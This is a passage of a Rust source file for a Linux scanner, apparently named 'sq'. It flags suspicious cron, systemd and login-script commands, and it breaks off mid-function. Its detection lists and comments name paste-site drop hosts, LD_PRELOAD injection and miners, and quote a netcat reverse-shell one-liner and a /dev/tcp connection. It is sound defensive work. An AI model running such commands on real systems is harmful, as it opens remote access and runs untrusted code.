/*
 * Copyright (c) 2026.
 * Created by Andy Pangaribuan
 *
 * This product is protected by copyright and distributed under
 * licenses restricting copying, distribution and decompilation.
 * All Rights Reserved.
 */

//! What cron jobs, services and login scripts start, and what is suspicious in it.
//!
//! Every file is read the way the program reads it that runs it: cron takes each line for itself, systemd knows other
//! comments than a shell, and `#!` means something only in a file that is started as a program. A rule that does not fit
//! is a way to hide: a line that sq takes for a comment, or for the end of the one before.

use super::super::jobs::{base, cron_command, cron_setting};
use super::super::shell::{
    Command, Grammar, IN_QUOTES, Language, MAX_DEPTH, Numbered, OUTPUT, Pipeline, assignment, is_keyword, is_redirection, parse_numbered,
    parse_shell,
};
use super::super::sys::{self, Level};
use super::{Area, in_shared_memory, in_temp, is_hidden, is_hidden_in_system, is_hidden_in_temp, is_odd_place, is_one_of, mines, resolve};
use crate::util;
use std::borrow::Cow;
use std::collections::BTreeSet;

// ---------------------------------------------------------------------------------------------------------------------
// Where something comes from
// ---------------------------------------------------------------------------------------------------------------------

/// What a command prints, from harmless to certainly not: something of this network, a file from a site with a name, one
/// from a bare address or a page where anybody can leave a text, and text that was encoded so that nobody can read it.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
enum Flow {
    Near,
    Named,
    Nameless,
    Encoded,
}

/// Pages where anybody can leave a file without a name.
const DROP_PAGES: &str = "pastebin.com paste.ee hastebin.com ghostbin.com rentry.co termbin.com ix.io sprunge.us 0x0.st transfer.sh \
    file.io temp.sh bashupload.com cdn.discordapp.com ngrok.io ngrok-free.app trycloudflare.com";

fn host_flow(host: &str) -> Flow {
    let host = host.trim_matches(['[', ']']).to_ascii_lowercase();
    if host == "localhost" || sys::is_private_address(&host) {
        return Flow::Near;
    }
    // an address can also be written as one number: http://3405803783/x
    let number = !host.is_empty() && host.chars().all(|c| c.is_ascii_digit());
    let anonymous = |h: &str| DROP_PAGES.split_whitespace().any(|d| h == d || h.strip_suffix(d).is_some_and(|rest| rest.ends_with('.')));
    if number || host.parse::<std::net::IpAddr>().is_ok() || host.contains(".onion") || host.starts_with("onion.") || anonymous(&host) {
        return Flow::Nameless;
    }
    Flow::Named
}

/// Where a download comes from: the address among the arguments. In a variable: a name, for all sq knows.
fn download_flow(args: &[&str]) -> Flow {
    let bare = |a: &&&str| !a.starts_with(['-', '/', '.', '$']) && a.contains('.');
    let Some(url) = args.iter().find(|a| a.contains("://")).or_else(|| args.iter().find(bare)) else {
        return Flow::Named;
    };
    let rest = url.split_once("://").map_or(*url, |(_, rest)| rest);
    let host = rest.split(['/', '?']).next().unwrap_or("");
    let host = host.rsplit('@').next().unwrap_or(host);
    host_flow(if host.starts_with('[') { host.split(']').next().unwrap_or("") } else { host.split(':').next().unwrap_or("") })
}

/// `\x63\x75\x72\x6c`, `\143\165…`: letters written as numbers.
fn is_in_numbers(text: &str) -> bool {
    let is_number = |rest: &str| {
        let digits = |text: &str, n: usize, radix| text.len() >= n && text.chars().take(n).all(|c: char| c.is_digit(radix));
        rest.strip_prefix('x').is_some_and(|hex| digits(hex, 2, 16)) || digits(rest, 3, 8)
    };
    text.split('\\').skip(1).filter(|rest| is_number(rest)).count() >= 4
}

/// What a command, or a group of commands, prints.
fn flow(cmd: &Command) -> Option<Flow> {
    let own = cmd.program().and_then(|(name, args)| {
        let short = |c: char| args.iter().any(|a| a.starts_with('-') && !a.starts_with("--") && a.contains(c));
        match base(name) {
            // a socket on this server: that is how cloud-init talks to itself
            "nc" | "ncat" | "netcat" if short('U') => Some(Flow::Near),
            "curl" | "wget" | "fetch" | "aria2c" | "lynx" | "GET" | "nc" | "ncat" | "netcat" | "telnet" => Some(download_flow(&args)),
            // the text of a name server's record
            "dig" | "host" | "nslookup" => Some(Flow::Named),
            "base64" | "base32" | "basenc" => (args.contains(&"--decode") || short('d') || short('D')).then_some(Flow::Encoded),
            "xxd" => short('r').then_some(Flow::Encoded),
            "openssl" => args.contains(&"-d").then_some(Flow::Encoded),
            "uudecode" | "rev" => Some(Flow::Encoded),
            "echo" | "printf" => args.iter().any(|a| is_in_numbers(a)).then_some(Flow::Encoded),
            // `$CURL https://example.com/x`, `$(command -v wget) -qO- …`
            _ if name.starts_with('$') && args.iter().any(|a| a.contains("://")) => Some(download_flow(&args)),
            _ => None,
        }
    });
    let connections = cmd.words.iter().filter_map(|w| connection(w));
    own.into_iter().chain(connections).chain(cmd.group.iter().flatten().filter_map(flow)).max()
}

/// `</dev/tcp/203.0.113.7/80`: the shell's own connection.
fn connection(word: &str) -> Option<Flow> {
    let to = Some(word).filter(|w| is_redirection(w))?.split_once('<')?.1.trim_start_matches(['>', '<']).strip_prefix("/dev/tcp/")?;
    Some(host_flow(to.split('/').next().unwrap_or("")))
}

/// The value of an option: `-o x`, `-sSLo x`, `-ox`, `--output x`, `--output=x`.
fn value_of(args: &[&str], short: Option<char>, long: &str) -> Option<String> {
    args.iter().enumerate().find_map(|(i, a)| {
        let next = || args.get(i + 1).map(|v| v.to_string());
        if a.starts_with("--") {
            let rest = a.strip_prefix(long)?;
            return if rest.is_empty() { next() } else { rest.strip_prefix('=').map(String::from) };
        }
        let (_, rest) = a.strip_prefix('-')?.split_once(short?)?;
        if rest.is_empty() { next() } else { Some(rest.to_string()) }
    })
}

/// The files a command writes with something from elsewhere in them. `input`: what comes in through the pipe.
fn saved(cmd: &Command, input: Option<Flow>) -> Vec<(String, Flow)> {
    let mut out: Vec<(String, Flow)> = Vec::new();
    // `> file`; a number other than 1 in front of it is about messages
    let target = |w: &String| {
        let file = w.strip_prefix('&').or_else(|| w.strip_prefix('1')).unwrap_or(w).strip_prefix('>')?.trim_start_matches(['>', '|']);
        (!file.is_empty() && !file.starts_with('&')).then(|| file.to_string())
    };
    if let Some(printed) = flow(cmd).max(input) {
        out.extend(cmd.words.iter().filter_map(target).map(|file| (file, printed)));
    }
    let Some((name, args)) = cmd.program() else {
        return out;
    };
    let names = |a: &&&str| !a.starts_with('-') && !a.is_empty();
    if let ("tee", Some(input)) = (base(name), input) {
        out.extend(args.iter().filter(names).map(|a| (a.to_string(), input)));
    }
    let of_wget = match base(name) {
        "curl" | "fetch" => false,
        "wget" => true,
        _ => return out,
    };
    let from = download_flow(&args);
    let (short, long) = if of_wget { ('O', "--output-document") } else { ('o', "--output") };
    let given = value_of(&args, Some(short), long);
    let folder = if of_wget { value_of(&args, Some('P'), "--directory-prefix") } else { value_of(&args, None, "--output-dir") };
    let within = |file: String| match &folder {
        Some(folder) if !file.starts_with('/') => format!("{}/{}", folder.trim_end_matches('/'), file),
        _ => file,
    };
    // without a name for it, the file is called like the last part of the address
    let own_name = of_wget || args.iter().any(|a| *a == "--remote-name" || (a.starts_with('-') && !a.starts_with("--") && a.contains('O')));
    let bare = |a: &&&str| !a.starts_with(['-', '/', '.', '$']) && a.contains('.') && a.contains('/');
    let url = args.iter().find(|a| a.contains("://")).or_else(|| args.iter().find(bare));
    let url = url.and_then(|u| u.split('?').next()?.rsplit('/').next()).filter(|n| !n.is_empty());
    match given {
        Some(file) if file != "-" => out.push((if of_wget { file } else { within(file) }, from)),
        None if own_name => out.extend(url.map(|n| (within(n.to_string()), from))),
        _ => {}
    }
    out
}

/// It compares a file with a checksum or a signature, and the job stops when they differ.
fn verifies(program: &str, args: &[&str]) -> bool {
    match base(program) {
        "sha256sum" | "sha512sum" | "shasum" | "sha1sum" | "b2sum" => {
            args.iter().any(|a| *a == "--check" || (a.starts_with('-') && !a.starts_with("--") && a.contains('c')))
        }
        "gpg" | "gpg2" => args.contains(&"--verify"),
        "gpgv" | "minisign" | "signify" => true,
        "cosign" | "openssl" => args.iter().any(|a| a.trim_start_matches('-').starts_with("verify")),
        _ => false,
    }
}

/// Does it run what it gets as the commands of a shell: `sh`, `su - lena`, `at now`?
fn runs_commands(name: &str, args: &[&str]) -> bool {
    let (mut name, mut args) = (name, args);
    // `chroot / unshare -m sh`
    while matches!(base(name), "chroot" | "nsenter" | "unshare") {
        let Some((program, rest)) = started_behind(name, args).split_first() else {
            return false;
        };
        (name, args) = (program, rest);
    }
    match base(name) {
        "at" => !args.iter().any(|a| matches!(*a, "-f" | "-l" | "-d" | "-r" | "-c")),
        "batch" => true,
        "su" | "runuser" => !args.iter().any(|a| matches!(*a, "-c" | "--command" | "-u" | "--user")),
        _ => Language::of(name) == Some(Language::Shell) && Language::Shell.runs_input(args),
    }
}

/// The commands that a program starts aside, or for each file: `screen -dmS x a b`, `systemd-run --unit=x a b`,
/// `find / -exec a {} \;`. Words that stand alone and have a blank are for a shell.
fn started_aside<'a>(name: &str, args: &[&'a str]) -> Vec<Vec<Cow<'a, str>>> {
    let words = |words: &[&'a str]| (!words.is_empty()).then(|| words.iter().map(|w| Cow::from(*w)).collect());
    match base(name) {
        "start-stop-daemon" => {
            let is_program = |a: &&str| matches!(*a, "-x" | "--exec" | "-a" | "--startas");
            let starts = args.iter().any(|a| matches!(*a, "-S" | "--start"));
            args.windows(2).filter(|w| starts && is_program(&w[0])).map(|w| vec![w[1].into()]).collect()
        }
        "find" => {
            let runs = |a: &&str| matches!(*a, "-exec" | "-execdir" | "-ok" | "-okdir");
            // `find /dev/shm/x -exec {} \;`: what lies in there. (A long path would stand there again and again.)
            let from = args.first().filter(|a| !a.starts_with(['-', '(', '!'])).unwrap_or(&".");
            let from = if from.len() > MAX_FOLDER { resolve("", from).chars().take(MAX_FOLDER).collect() } else { from.to_string() };
            let word = |a: &&'a str| if *a == "{}" { format!("{}/x", from).into() } else { Cow::from(*a) };
            let commands = args.split(runs).skip(1).map(|rest| rest.iter().map(word).take_while(|a| !matches!(&**a, ";" | "+")).collect());
            commands.collect()
        }
        "tmux" => args.split(|a| *a == ";").filter_map(|args| words(started_behind(name, args))).collect(),
        _ => words(started_behind(name, args)).into_iter().collect(),
    }
}

/// More of a folder's name does not say more about it.
const MAX_FOLDER: usize = 300;

/// The words of `tmux` that start something: `tmux new -d a`. The others only name files and sessions.
const OF_TMUX: &str = "new-session new-window neww split-window splitw respawn-pane respawnp respawn-window respawnw run-shell if-shell \
    display-popup popup pipe-pane pipep send-keys";

/// The command behind the options of a program that starts it: `unshare -m a b` → `a b`.
fn started_behind<'a, 'b>(name: &str, args: &'b [&'a str]) -> &'b [&'a str] {
    // the letters and the names of the options that take a value, and how many words stand in front of the command
    let (letters, names, mut before) = match base(name) {
        "systemd-run" => {
            const NAMES: &str = "unit property description slice uid gid nice working-directory setenv service-type on-active on-boot \
                on-startup on-unit-active on-unit-inactive on-calendar timer-property path-property socket-property host machine";
            ("HMpuE", NAMES, 0)
        }
        "screen" => ("cehpsStT", "", 0),
        "tmux" => ("cefFLlNnsStTxy", "", 1),
        "xargs" => ("adEILnPs", "arg-file delimiter max-lines max-args max-procs max-chars process-slot-var", 0),
        "watch" => ("n", "interval", 0),
        "chroot" => ("", "groups userspec", 1),
        "nsenter" => ("tSGW", "target setuid setgid wdns", 0),
        "unshare" => ("RwSGl", "root wd setuid setgid propagation setgroups map-user map-group map-users map-groups monotonic boottime", 0),
        // `/lib64/ld-linux-x86-64.so.2 /dev/shm/x`: that way a program starts where none may be started
        loader if loader.starts_with("ld-") && loader.contains(".so") => ("", "library-path preload audit argv0 inhibit-rpath", 0),
        _ => return &[],
    };
    let mut rest = args;
    while let [word, more @ ..] = rest {
        if *word == "--" {
            return more;
        } else if let Some(option) = word.strip_prefix("--") {
            if matches!(option, "list" | "verify") {
                // of the loader: it only looks at the program
                return &[];
            }
            rest = &more[usize::from(is_one_of(names, option)).min(more.len())..];
        } else if let Some(option) = word.strip_prefix('-').filter(|o| !o.is_empty()) {
            // `-dmS x`, and `-n5` has it already
            let takes = option.chars().position(|c| letters.contains(c)) == Some(option.chars().count() - 1);
            rest = &more[usize::from(takes).min(more.len())..];
        } else if before > 0 {
            if base(name) == "tmux" && !OF_TMUX.split_whitespace().any(|command| command.starts_with(word)) {
                return &[];
            }
            before -= 1;
            rest = more;
        } else {
            break;
        }
    }
    rest
}

// ---------------------------------------------------------------------------------------------------------------------
// Commands
// ---------------------------------------------------------------------------------------------------------------------

const DECODES: &str = "decodes text that is made unreadable, and runs it";
const STARTS_NAMELESS: &str = "loads a file from a bare IP address or an anonymous page, and starts it";
const STARTS_LOADED: &str = "loads a file from the internet and starts it, whatever is in it that day";
const FETCHES_NAMELESS: &str = "loads a script from a bare IP address or an anonymous page, and runs it at once";
const FETCHES: &str = "loads a script from the internet and runs it at once, whatever is in it that day";
const OPENS_SHELL: &str = "opens a shell to another machine";
const OWN_CONNECTION: &str = "talks to a bare IP address on the internet through /dev/tcp, without a program for it";
const STARTS_SHM: &str = "starts a program from /dev/shm, a folder in RAM";
const STARTS_HIDDEN: &str = "starts a hidden program";
const STARTS_TEMP: &str = "starts a program from /tmp, where every account of this server can put its own";
const LOADS_LIBRARY: &str = "forces a library from /tmp or a hidden folder into programs";
/// Not certain, and still worth a word in somebody's own login script.
pub const LOADS_FOREIGN_LIBRARY: &str = "forces a library that no package brought into every program it starts";
const ODD_LIBRARY_FOLDER: &str = "makes programs look for their libraries in /tmp or a hidden folder";
const ODD_PROGRAM_FOLDER: &str = "looks for programs in /tmp or a hidden folder";
const MINES: &str = "starts a crypto miner";
/// Not certain either: nobody writes that by hand, and it is a way to keep sq busy.
pub const TOO_DEEP: &str = "has so many commands inside of other ones that sq did not read it to its end";

/// Looks through the commands of one job.
#[derive(Default)]
struct Inspector {
    /// Where the last `cd` went.
    folder: String,
    depth: usize,
    signs: Vec<(Level, &'static str)>,
    /// Files that the commands so far have loaded or decoded.
    loaded: Vec<(String, Flow)>,
    /// Libraries that are forced into programs, from a place where a library can be; and all of them so far.
    libraries: Vec<String>,
    known: BTreeSet<String>,
    /// What cron gives the command to read (`sh%commands`).
    typed: String,
    /// So many bytes it may still read. What stands in a command inside of another one is read once more for each of them.
    left: usize,
    /// It had to stop.
    cut: bool,
    /// What it reads is a line in the middle of a text: a path there can be a name in a list, and no program.
    in_text: bool,
    /// It reads as dash does, which does not know `[[`.
    dash: bool,
}

/// More files than any job loads, and more libraries than anybody forces into programs.
const MAX_LOADED: usize = 200;
const MAX_LIBRARIES: usize = 50;
/// No path is longer.
const MAX_PATH: usize = 4_096;
/// How much is read of a file: so many times its size, and this much on top.
const READ_AGAIN: usize = 20;
const READ_AT_LEAST: usize = 64 << 10;

impl Inspector {
    /// Takes so many bytes of what it may read.
    fn may_read(&mut self, bytes: usize) -> bool {
        let left = self.left.checked_sub(bytes + 1);
        self.cut |= left.is_none();
        self.left = left.unwrap_or(0);
        left.is_some()
    }

    fn note(&mut self, level: Level, what: &'static str) {
        if !self.signs.contains(&(level, what)) {
            self.signs.push((level, what));
        }
    }

    fn note_flow(&mut self, flow: Option<Flow>) {
        match flow {
            Some(Flow::Encoded) => self.note(Level::Fail, DECODES),
            Some(Flow::Nameless) => self.note(Level::Fail, FETCHES_NAMELESS),
            Some(Flow::Named) => self.note(Level::Warn, FETCHES),
            Some(Flow::Near) | None => {}
        }
    }

    /// `shells`: the ones that may get the whole text like this, and don't agree on what is a comment, a quote or a text.
    fn text(&mut self, text: &str, shells: &[Grammar]) {
        self.cut |= self.depth >= MAX_DEPTH;
        if self.depth >= MAX_DEPTH || !self.may_read(text.len()) {
            return;
        }
        self.depth += 1;
        let text = spelled_out(text);
        if let Some((level, what)) = network_shell(&text) {
            self.note(level, what);
        }
        let (list, whole) = parse_shell(&text);
        self.cut |= !whole;
        let before = self.folder.clone();
        self.list(&list, None);
        let mut known = vec![list];
        for shell in shells {
            let list: Vec<Pipeline> = parse_numbered(&text, *shell).list.into_iter().map(|(.., pipeline)| pipeline).collect();
            if (!known.contains(&list) || is_read_anew(*shell, &text)) && self.may_read(text.len()) {
                let behind = std::mem::replace(&mut self.folder, before.clone());
                let dash = std::mem::replace(&mut self.dash, *shell == Grammar::Dash);
                self.list(&list, None);
                (self.folder, self.dash) = (behind, dash);
                known.push(list);
            }
        }
        self.depth -= 1;
    }

    /// `from`: what comes in through the pipe in front of the group these commands are in.
    fn list(&mut self, list: &[Pipeline], from: Option<Flow>) {
        for pipeline in list {
            let mut input = from;
            let in_text = self.in_text;
            for cmd in pipeline {
                self.command(cmd, input);
                self.keep_loaded(cmd, input);
                input = input.max(flow(cmd));
                // for bash all of `[[ $x =~ ^/a/|/.b/ ]]` is one test
                let has = |word: &str| cmd.words.iter().any(|w| w == word);
                let is_test = !self.dash && cmd.words.iter().find(|w| !is_keyword(w)).is_some_and(|w| w == "[[");
                self.in_text |= is_test && has("=~") && !has("]]");
            }
            self.in_text = in_text;
            let names: Vec<(&str, Vec<&str>)> = pipeline.commands.iter().filter_map(Command::program).collect();
            // cat /tmp/x | sh
            for pair in names.windows(2) {
                if Language::of(pair[1].0).is_some_and(|l| l.runs_input(&pair[1].1)) {
                    printed_files(pair[0].0, &pair[0].1).for_each(|file| self.read_by_shell(file));
                }
            }
            // echo '/tmp/x &' | sh
            for pair in pipeline.commands.windows(2) {
                if pair[1].program().is_some_and(|(name, args)| runs_commands(name, &args))
                    && let Some(text) = pair[0].prints(None)
                {
                    self.other_shell(&text);
                }
            }
            // cat /tmp/f | sh -i 2>&1 | nc 203.0.113.7 4242 > /tmp/f
            let shell = names.iter().position(|(name, args)| Language::of(name) == Some(Language::Shell) && args.contains(&"-i"));
            let network = names.iter().rposition(|(name, _)| matches!(base(name), "nc" | "ncat" | "netcat" | "telnet" | "openssl"));
            if shell.zip(network).is_some_and(|(shell, network)| shell < network) {
                self.note(Level::Fail, OPENS_SHELL);
            }
        }
    }

    /// Remember the files that hold something from elsewhere after this command, under every name they get.
    fn keep_loaded(&mut self, cmd: &Command, input: Option<Flow>) {
        let mut files: Vec<(String, Flow)> = saved(cmd, input).into_iter().map(|(file, flow)| (self.full_path(&file), flow)).collect();
        if let Some((name, args)) = cmd.program() {
            let names: Vec<&str> = args.iter().copied().filter(|a| !a.starts_with('-')).collect();
            if verifies(name, &args) {
                self.loaded.retain(|(_, flow)| *flow != Flow::Named);
            } else if let ("mv" | "cp" | "install" | "ln", [.., from, to]) = (base(name), &names[..])
                && let from = self.full_path(from)
                && let Some(flow) = self.flow_of(&from)
            {
                let to = self.full_path(to);
                files.push((if to.ends_with('/') { format!("{}{}", to, base(&from)) } else { to }, flow));
            }
        }
        for (file, flow) in files {
            // what is written twice holds the last text
            self.loaded.retain(|(name, _)| *name != file);
            if flow > Flow::Near && self.loaded.len() < MAX_LOADED {
                self.loaded.push((file, flow));
            }
        }
    }

    /// Where the content of this file came from, when the job itself has loaded it.
    fn flow_of(&self, path: &str) -> Option<Flow> {
        // a name alone is found in the folders of the programs
        let is_same = |file: &str| {
            let folder = file.strip_suffix(path).filter(|_| !path.contains('/'));
            file == path
                || folder
                    .is_some_and(|f| matches!(f, "/usr/local/bin/" | "/usr/local/sbin/" | "/usr/bin/" | "/usr/sbin/" | "/bin/" | "/sbin/"))
        };
        self.loaded.iter().find(|(file, _)| is_same(file)).map(|(_, flow)| *flow)
    }

    fn change_folder(&mut self, to: Option<&str>) {
        self.folder = match to {
            // home, or where it was before: not known here
            None | Some("-" | "~") => String::new(),
            Some(to) => Some(self.full_path(to)).filter(|path| path.len() < MAX_PATH).unwrap_or_default(),
        };
    }

    /// `NAME=value`: some of these change every program that is started with them.
    fn setting(&mut self, name: &str, value: &str) {
        let of_system = |path: &str| path.starts_with("/usr/") || path.starts_with("/lib");
        let odd_library = |path: &str| is_odd_place(path) || is_hidden_in_system(path) || (is_hidden(path) && of_system(path));
        // (programs do lie in hidden folders below /usr: `/usr/src/app/node_modules/.bin`, `/usr/local/app/.venv/bin`)
        let odd_program = |path: &str| is_odd_place(path) || is_hidden_in_system(path);
        let parts = || value.split([':', ' ', ';']).filter(|p| !p.is_empty());
        let (what, odd): (_, &dyn Fn(&str) -> bool) = match name {
            "LD_PRELOAD" | "LD_AUDIT" => {
                for library in parts() {
                    let path = self.full_path(library);
                    if in_temp(&path) || odd_library(&path) {
                        self.note(Level::Fail, LOADS_LIBRARY);
                    } else if !self.known.contains(library) {
                        if self.known.len() >= MAX_LIBRARIES {
                            self.cut = true;
                            break;
                        }
                        self.known.insert(library.to_string());
                        self.libraries.push(library.to_string());
                    }
                }
                return;
            }
            "LD_LIBRARY_PATH" => (ODD_LIBRARY_FOLDER, &odd_library),
            // where systemd looks for the program of an `Exec` line
            "PATH" | "ExecSearchPath" => (ODD_PROGRAM_FOLDER, &odd_program),
            // bash runs it before every prompt
            "PROMPT_COMMAND" => return self.other_shell(value),
            // every bash that runs a script reads this file first
            "BASH_ENV" => return self.read_by_shell(value),
            // cron runs its jobs with it
            "SHELL" => return self.start(value),
            _ => return,
        };
        for folder in parts() {
            // `/tmp` is the folder that `/tmp/x` is in
            let folder = format!("{}/", self.full_path(folder).trim_end_matches('/'));
            if odd(&folder) {
                self.note(Level::Fail, what);
            } else if in_temp(&folder) {
                self.note(Level::Warn, what);
            }
        }
    }

    /// `input`: what comes in through the pipe.
    fn command(&mut self, cmd: &Command, input: Option<Flow>) {
        // `$(cd /tmp; …)` and `(cd /tmp; …)` go there for themselves only
        let folder = self.folder.clone();
        self.list(&cmd.inner, None);
        self.folder.clone_from(&folder);
        self.list(&cmd.group, input);
        if cmd.subshell {
            self.folder = folder;
        }
        // these only print what they are told
        const PRINTERS: &str = "echo printf logger grep egrep fgrep sed awk";
        let apart = cmd.taken_apart();
        let starters: Vec<&str> = apart.starters().collect();
        // (`PATH+=:/x` stands where the program does)
        let started = apart.program.iter().filter(|(name, _)| !is_one_of(PRINTERS, base(name)));
        let words = apart.front.iter().chain(started.flat_map(|(name, args)| [name].into_iter().chain(args))).copied();
        // `PATH+=:/x` adds to what is there
        let added = |w: &'_ str| w.find("+=").filter(|at| w.find('=') == Some(at + 1));
        for word in words {
            if let Some(at) = added(word).filter(|at| assignment(&format!("{}=", &word[..*at])).is_some()) {
                self.setting(&word[..at], &word[at + 2..]);
            } else if let Some((name, value)) = assignment(word) {
                self.setting(name, value);
            }
        }
        // `/tmp/.x/sudo rm x`: it says that it only starts another program
        for starter in starters.iter().filter(|word| word.contains('/')) {
            self.start(starter);
        }
        let Some((name, args)) = apart.program else {
            return;
        };
        if name == OUTPUT {
            // the output of another command is the command. `export $(…)` only keeps it
            if !starters.contains(&"export") {
                self.output_of(cmd);
            }
            return;
        }
        // a name without a folder is a program of the system, not a file of this one
        let started = if name.contains('/') { self.full_path(name) } else { name.to_string() };
        self.place(&started);
        if mines(base(name), &args) {
            self.note(Level::Fail, MINES);
        }
        match base(name) {
            "cd" | "pushd" => self.change_folder(args.iter().copied().find(|a| *a == "-" || !a.starts_with('-'))),
            "eval" => {
                self.output_of(cmd);
                self.text(&args.join(" "), ANY_SHELL);
            }
            "." | "source" => {
                self.output_of(cmd);
                if let Some(file) = args.first() {
                    self.read_by_shell(file);
                }
            }
            // they run later: when somebody types the name, and when the shell ends
            "alias" => {
                for (_, commands) in args.iter().filter_map(|a| a.split_once('=')) {
                    self.other_shell(commands);
                }
            }
            "trap" => {
                if let Some(commands) = args.iter().find(|a| !a.starts_with('-')) {
                    self.other_shell(commands);
                }
            }
            // (`script -qc 'a' /dev/null` keeps what a program prints)
            "su" | "runuser" | "sg" | "script" => {
                let gives_code = |a: &&str| *a == "--command" || (a.starts_with('-') && !a.starts_with("--") && a.ends_with('c'));
                if let Some(at) = args.iter().position(gives_code)
                    && let Some(code) = args.get(at + 1)
                {
                    self.other_shell(code);
                } else if runs_commands(name, &args) {
                    self.other_shell(&cmd.input);
                }
            }
            "at" | "batch" => {
                if let Some(at) = args.iter().position(|a| *a == "-f")
                    && let Some(file) = args.get(at + 1)
                {
                    self.read_by_shell(file);
                } else if runs_commands(name, &args) {
                    self.other_shell(&cmd.input);
                }
            }
            "nc" | "ncat" | "netcat" | "nc.traditional" => {
                let given = |a: &&str| {
                    (a.starts_with('-') && !a.starts_with("--") && a.ends_with(['e', 'c'])) || matches!(*a, "--exec" | "--sh-exec")
                };
                if args.iter().position(given).and_then(|i| args.get(i + 1)).is_some_and(|p| starts_bare_shell(p)) {
                    self.note(Level::Fail, OPENS_SHELL);
                }
            }
            "socat" => {
                let started = |a: &&str| {
                    let lower = a.to_ascii_lowercase();
                    lower.split_once("exec:").or_else(|| lower.split_once("system:")).is_some_and(|(_, p)| starts_bare_shell(p))
                };
                if args.iter().any(started) {
                    self.note(Level::Fail, OPENS_SHELL);
                }
            }
            _ => {
                let aside = started_aside(name, &args);
                if !aside.is_empty() && runs_commands(name, &args) {
                    // `chroot / sh <<EOF`
                    self.other_shell(&cmd.input);
                }
                aside.iter().for_each(|words| self.aside(words));
            }
        }
        let Some(language) = Language::of(name) else {
            return;
        };
        let runs_input = language.runs_input(&args);
        let (code, script) = (language.code(&args), language.script(&args));
        // `bash -c "$(curl …)"`, `bash <(curl …)`; for `python3 x.py "$(curl …)"` it is only a text
        let run = if runs_input { args.iter().any(|a| a.contains(OUTPUT)) } else { code.or(script).is_some_and(|x| x.contains(OUTPUT)) };
        if run {
            self.output_of(cmd);
        }
        if runs_input {
            self.note_flow(input);
            self.input_of(language, cmd);
        }
        if let Some(code) = code {
            self.code(language, code, true);
        } else if let Some(script) = script {
            self.start(script);
        }
    }

    /// A command that another program starts: its words, or one text for a shell.
    fn aside(&mut self, words: &[Cow<str>]) {
        if let [text] = words
            && text.contains(char::is_whitespace)
        {
            return self.other_shell(text);
        }
        if self.depth >= MAX_DEPTH {
            self.cut = true;
            return;
        }
        let word = |w: &Cow<str>| if is_redirection(w) { format!("{}{}", IN_QUOTES, w) } else { w.to_string() };
        self.depth += 1;
        self.command(&Command { words: words.iter().map(word).collect(), ..Command::default() }, None);
        self.depth -= 1;
    }

    /// What the commands in `$(…)` and `<(…)` print is run: `eval "$(cat /tmp/x)"`, `. <(curl …)`.
    fn output_of(&mut self, cmd: &Command) {
        self.note_flow(cmd.inner.iter().flatten().filter_map(flow).max());
        for (name, args) in cmd.inner.iter().flatten().filter_map(Command::program) {
            printed_files(name, &args).for_each(|file| self.read_by_shell(file));
        }
    }

    /// The commands in this file are run. A hidden file with settings is normal (`. /etc/app/.env`), a hidden folder of
    /// the system is not.
    fn read_by_shell(&mut self, file: &str) {
        let path = self.full_path(file);
        let folder = path.rsplit_once('/').map_or("", |(folder, _)| folder);
        if in_temp(&path) || is_hidden_in_system(folder) || self.flow_of(&path).is_some() {
            self.place(&path);
        }
    }

    /// The commands that a shell, or an interpreter, reads: `<<EOF`, `<<< text`, `< file`, and what cron gives it.
    fn input_of(&mut self, language: Language, cmd: &Command) {
        let mut text = std::mem::take(&mut self.typed);
        for word in &cmd.words {
            if word.starts_with('<') && word.contains(OUTPUT) {
                // `bash < <(curl …)`, `bash <<< "$(curl …)"`
                self.output_of(cmd);
            }
            if let Some(here) = word.strip_prefix("<<<") {
                text = here.to_string();
            } else if let Some(from) = connection(word) {
                self.note_flow(Some(from));
            } else if let Some(file) = word.strip_prefix('<').filter(|f| !f.starts_with(['<', '&', '>'])) {
                self.start(file);
            }
        }
        if !cmd.input.is_empty() {
            text.clone_from(&cmd.input);
        }
        self.code(language, &text, false);
    }

    /// The text of another shell, or of a program in another language. `one_liner`: all of it stands on the command line.
    fn code(&mut self, language: Language, code: &str, one_liner: bool) {
        if code.is_empty() {
            return;
        }
        if language == Language::Shell {
            return self.other_shell(code);
        }
        if !self.may_read(code.len()) {
            return;
        }
        let parts: Vec<&str> = if one_liner { vec![code] } else { code.lines().collect() };
        for what in parts.into_iter().filter_map(|part| code_sign(part, one_liner)) {
            self.note(Level::Fail, what);
        }
        self.calls(code, language != Language::Python);
    }

    /// The commands that code in another language starts.
    fn calls(&mut self, code: &str, backticks: bool) {
        let (commands, whole) = shell_calls(code, backticks, self.left);
        self.cut |= !whole;
        for command in commands {
            self.other_shell(&command);
        }
    }

    /// The commands of another shell: it starts in this folder, and this one stays where it is.
    fn other_shell(&mut self, code: &str) {
        let folder = self.folder.clone();
        self.text(code, ANY_SHELL);
        self.folder = folder;
    }

    /// `./x` and `x` after a `cd /tmp` are `/tmp/x`, and so are `//tmp/x` and `/opt/../tmp/x`. Without a folder only the
    /// `./` goes.
    fn full_path(&mut self, path: &str) -> String {
        // (in a long folder, a short name costs as much as the folder is long)
        if path.starts_with(['~', '$']) || (!path.starts_with('/') && !self.may_read(self.folder.len())) {
            return path.to_string();
        }
        if path.starts_with('/') || self.folder.starts_with('/') {
            let end = if path.ends_with('/') && !path.trim_end_matches('/').is_empty() { "/" } else { "" };
            return format!("{}{}", resolve(&format!("{}/x", self.folder.trim_end_matches('/')), path), end);
        }
        let path = path.trim_start_matches("./");
        if self.folder.is_empty() { path.to_string() } else { format!("{}/{}", self.folder.trim_end_matches('/'), path) }
    }

    /// This program or script is started, whatever folder it is named in.
    fn start(&mut self, file: &str) {
        let path = self.full_path(file);
        self.place(&path);
    }

    /// The program or script at this place is started.
    fn place(&mut self, path: &str) {
        match self.flow_of(path) {
            Some(Flow::Encoded) => self.note(Level::Fail, DECODES),
            Some(Flow::Nameless) => self.note(Level::Fail, STARTS_NAMELESS),
            Some(Flow::Named) => self.note(Level::Warn, STARTS_LOADED),
            Some(Flow::Near) | None => {}
        }
        if self.in_text {
            // as the shell reads the file, it is no command there
        } else if in_shared_memory(path) {
            self.note(Level::Fail, STARTS_SHM);
        } else if is_hidden_in_temp(path) || is_hidden_in_system(path) {
            self.note(Level::Fail, STARTS_HIDDEN);
        } else if in_temp(path) {
            self.note(Level::Warn, STARTS_TEMP);
        }
    }
}

/// `cat /tmp/x`: the files that this command prints as they are.
fn printed_files<'a>(name: &str, args: &[&'a str]) -> impl Iterator<Item = &'a str> + use<'a> {
    const PRINT: &str = "cat tac head tail";
    let files: Vec<&str> =
